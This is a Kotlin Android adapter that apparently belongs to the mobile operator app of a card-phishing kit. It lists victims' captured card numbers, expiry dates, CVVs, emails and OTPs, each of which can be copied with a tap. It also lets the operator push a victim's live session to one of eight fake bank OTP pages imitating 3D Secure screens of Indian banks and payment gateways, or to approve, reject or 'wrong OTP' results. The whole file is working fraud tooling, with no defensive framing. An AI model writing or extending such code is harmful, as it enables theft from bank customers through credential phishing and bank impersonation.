package com.mylove.app.ui

import android.animation.ValueAnimator
import android.app.Dialog
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.graphics.Color
import android.view.Gravity
import android.view.LayoutInflater
import android.view.View
import android.view.ViewGroup
import android.view.WindowManager
import android.widget.Button
import android.widget.ImageButton
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.recyclerview.widget.RecyclerView
import com.mylove.app.R
import com.mylove.app.model.CardEntry
import com.mylove.app.model.LogEntry
import com.mylove.app.net.AdminSocket
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

/**
 * Cards list. Mirrors every command from the web admin panel:
 * OTP (8 page flavors), Wrong OTP, Approve, Reject, Delete, mark-seen,
 * copy fields, OTP value display, activity log.
 */
class EntryAdapter(
    private val socket: AdminSocket?,
    private val onSeen: (String) -> Unit,
) : RecyclerView.Adapter<EntryAdapter.VH>() {

    private var items: List<CardEntry> = emptyList()
    private val expanded = HashSet<String>()

    fun submit(list: List<CardEntry>) {
        items = list
        notifyDataSetChanged()
    }

    override fun onCreateViewHolder(parent: ViewGroup, viewType: Int): VH {
        val v = LayoutInflater.from(parent.context)
            .inflate(R.layout.item_card_entry, parent, false)
        return VH(v)
    }

    override fun getItemCount(): Int = items.size

    override fun onBindViewHolder(holder: VH, position: Int) {
        val entry = items[position]
        holder.bind(entry)
    }

    inner class VH(v: View) : RecyclerView.ViewHolder(v) {
        private val avatar: TextView = v.findViewById(R.id.avatarLetter)
        private val onlineDot: View = v.findViewById(R.id.onlineDot)
        private val nameText: TextView = v.findViewById(R.id.nameText)
        private val timeText: TextView = v.findViewById(R.id.timeText)
        private val bankChip: TextView = v.findViewById(R.id.bankChip)
        private val statusBadge: TextView = v.findViewById(R.id.statusBadge)
        private val chevron: TextView = v.findViewById(R.id.chevron)
        private val cardNumberText: TextView = v.findViewById(R.id.cardNumberText)
        private val expiryText: TextView = v.findViewById(R.id.expiryText)
        private val cvvText: TextView = v.findViewById(R.id.cvvText)
        private val emailText: TextView = v.findViewById(R.id.emailText)
        private val otpBox: View = v.findViewById(R.id.otpBox)
        private val otpValueText: TextView = v.findViewById(R.id.otpValueText)
        private val otpCopyBtn: ImageButton = v.findViewById(R.id.otpCopyBtn)
        private val btnOtp: Button = v.findViewById(R.id.btnOtp)
        private val btnWrong: Button = v.findViewById(R.id.btnWrong)
        private val btnApprove: Button = v.findViewById(R.id.btnApprove)
        private val btnReject: Button = v.findViewById(R.id.btnReject)
        private val btnDelete: ImageButton = v.findViewById(R.id.btnDelete)
        private val logsContainer: View = v.findViewById(R.id.logsContainer)
        private val logsList: LinearLayout = v.findViewById(R.id.logsList)
        private val rowTop: View = v.findViewById(R.id.rowTop)
        private val root: View = v

        private var pulseAnim: ValueAnimator? = null

        fun bind(entry: CardEntry) {
            val ctx = root.context

            // Identity
            avatar.text = (entry.name.ifBlank { "U" }).first().uppercase()
            nameText.text = entry.name.ifBlank { "Unknown" }
            timeText.text = fmtTime(entry.timestamp)

            // Online dot
            onlineDot.setBackgroundResource(
                if (entry.online) R.drawable.dot_online else R.drawable.dot_offline
            )

            // Bank chip
            if (entry.bank != null) {
                bankChip.visibility = View.VISIBLE
                bankChip.text = entry.bank
            } else bankChip.visibility = View.GONE

            // Status badge
            val (bg, color, label) = when (entry.status) {
                "approved" -> Triple(R.drawable.bg_status_approved, R.color.green, "APPROVED")
                "rejected" -> Triple(R.drawable.bg_status_rejected, R.color.red, "REJECTED")
                "otp" -> Triple(R.drawable.bg_status_otp, R.color.purple, "OTP")
                else -> Triple(R.drawable.bg_status_pending, R.color.blue, "PENDING")
            }
            statusBadge.setBackgroundResource(bg)
            statusBadge.setTextColor(ctx.getColor(color))
            statusBadge.text = label

            // Dim finished cards like the web panel
            root.alpha = if (entry.status == "pending" || entry.status == "otp") 1f else 0.6f

            // Unseen glow — pulsing accent background
            pulseAnim?.cancel()
            if (!entry.seen) {
                root.setBackgroundResource(R.drawable.bg_card_unseen)
                pulseAnim = ValueAnimator.ofFloat(0.35f, 1f).apply {
                    duration = 900
                    repeatMode = ValueAnimator.REVERSE
                    repeatCount = ValueAnimator.INFINITE
                    addUpdateListener {
                        root.background?.alpha = (it.animatedValue as Float * 255).toInt()
                    }
                    start()
                }
            } else {
                root.setBackgroundResource(R.drawable.bg_card)
            }

            // Data fields (tap = copy)
            cardNumberText.text = entry.cardNumber.ifBlank { "—" }
            expiryText.text = entry.expiry.ifBlank { "—" }
            cvvText.text = entry.cvv.ifBlank { "—" }
            emailText.text = entry.email.ifBlank { "—" }
            listOf(cardNumberText, expiryText, cvvText, emailText).forEach { tv ->
                tv.setOnClickListener { copy(ctx, tv.text.toString()) }
            }

            // OTP box
            if (entry.otpValue != null) {
                otpBox.visibility = View.VISIBLE
                otpValueText.text = entry.otpValue
                otpCopyBtn.setOnClickListener { copy(ctx, entry.otpValue ?: return@setOnClickListener) }
            } else {
                otpBox.visibility = View.GONE
            }

            // Commands
            btnOtp.setOnClickListener { showOtpChooser(ctx, entry.sessionId) }
            btnWrong.setOnClickListener { socket?.sendDecision(entry.sessionId, "wrongotp"); markSeen(entry) }
            btnApprove.setOnClickListener { socket?.sendDecision(entry.sessionId, "success"); markSeen(entry) }
            btnReject.setOnClickListener { socket?.sendDecision(entry.sessionId, "fail"); markSeen(entry) }
            btnDelete.setOnClickListener {
                socket?.deleteEntry(entry.sessionId)
                Toast.makeText(ctx, "Deleted", Toast.LENGTH_SHORT).show()
            }

            // Expand / collapse logs
            val isExpanded = expanded.contains(entry.sessionId)
            chevron.rotation = if (isExpanded) 90f else 0f
            logsContainer.visibility = if (isExpanded) View.VISIBLE else View.GONE
            if (isExpanded) renderLogs(entry.logs)

            rowTop.setOnClickListener {
                if (isExpanded) expanded.remove(entry.sessionId) else expanded.add(entry.sessionId)
                notifyItemChanged(bindingAdapterPosition)
                if (!entry.seen) markSeen(entry)
            }
        }

        private fun markSeen(entry: CardEntry) {
            if (!entry.seen) {
                entry.seen = true
                socket?.markSeen(entry.sessionId)
                onSeen(entry.sessionId)
            }
        }

        private fun renderLogs(logs: List<LogEntry>) {
            logsList.removeAllViews()
            logs.take(60).forEach { log ->
                val row = LayoutInflater.from(logsList.context)
                    .inflate(R.layout.item_log, logsList, false)
                row.findViewById<TextView>(R.id.logTime).text = fmtTime(log.timestamp)
                row.findViewById<TextView>(R.id.logMessage).text = log.message
                logsList.addView(row)
            }
            if (logs.isEmpty()) {
                val tv = TextView(logsList.context).apply {
                    text = "No activity yet"
                    setTextColor(context.getColor(R.color.textFaint))
                    textSize = 11f
                }
                logsList.addView(tv)
            }
        }
    }

    // ── OTP chooser (8 pages, same as web) ──────────────────────
    private data class OtpOpt(val letter: String, val color: Int, val title: String, val desc: String, val action: String)

    private val otpOptions = listOf(
        OtpOpt("W", Color.parseColor("#4D8BFF"), "Wibmo OTP", "Bank 3D Secure + merchant table", "otp"),
        OtpOpt("R", Color.parseColor("#4D8BFF"), "Razorpay OTP", "Floating card + bottom sheet", "rzp-otp"),
        OtpOpt("B", Color.parseColor("#FFB028"), "Bank OTP (SBI)", "SBI 3D Secure with merchant details", "bank-otp"),
        OtpOpt("S", Color.parseColor("#2BD46A"), "SBI2 Bank OTP", "New SBI-style + real bank logos", "sbi2-otp"),
        OtpOpt("A", Color.parseColor("#BB6CFF"), "Axis Bank OTP", "Axis 3D Secure + EMI details", "axis-otp"),
        OtpOpt("I", Color.parseColor("#4D8BFF"), "ICICI Bank OTP", "ICICI self-hosted ACS", "icici-otp"),
        OtpOpt("C", Color.parseColor("#FFB028"), "SBI Card OTP", "SBI Card + Wibmo ACS", "sbicard-otp"),
        OtpOpt("K", Color.parseColor("#2BD46A"), "Kotak Bank OTP", "Kotak Mahindra + Wibmo ACS", "kotak-otp"),
    )

    private fun showOtpChooser(ctx: Context, sessionId: String) {
        val dialog = Dialog(ctx, R.style.Theme_MyLove_Dialog)
        val content = LayoutInflater.from(ctx).inflate(R.layout.sheet_otp_chooser, null)
        dialog.setContentView(content)

        val list = content.findViewById<LinearLayout>(R.id.otpOptionsList)
        otpOptions.forEach { opt ->
            val row = LayoutInflater.from(ctx).inflate(R.layout.item_otp_option, list, false)
            val letter = row.findViewById<TextView>(R.id.optionLetter)
            letter.text = opt.letter
            letter.setTextColor(opt.color)
            letter.background?.mutate()?.setTint((opt.color and 0x00FFFFFF) or 0x1F000000)
            row.findViewById<TextView>(R.id.optionTitle).text = opt.title
            row.findViewById<TextView>(R.id.optionDesc).text = opt.desc
            row.setOnClickListener {
                socket?.sendDecision(sessionId, opt.action)
                dialog.dismiss()
            }
            list.addView(row)
        }

        dialog.window?.apply {
            setLayout(
                (ctx.resources.displayMetrics.widthPixels * 0.92f).toInt(),
                WindowManager.LayoutParams.WRAP_CONTENT
            )
            setGravity(Gravity.BOTTOM)
            attributes.windowAnimations = android.R.style.Animation_Dialog
            setBackgroundDrawable(android.graphics.drawable.ColorDrawable(Color.TRANSPARENT))
        }
        dialog.show()
    }

    private fun copy(ctx: Context, text: String) {
        try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            cm.setPrimaryClip(ClipData.newPlainText("mylove", text))
            Toast.makeText(ctx, "Copied: $text", Toast.LENGTH_SHORT).show()
        } catch (e: Exception) {
            Toast.makeText(ctx, "Copy failed", Toast.LENGTH_SHORT).show()
        }
    }

    companion object {
        private val timeFmt = SimpleDateFormat("HH:mm:ss", Locale.ENGLISH)
        fun fmtTime(ts: Long): String = timeFmt.format(Date(ts))
    }
}
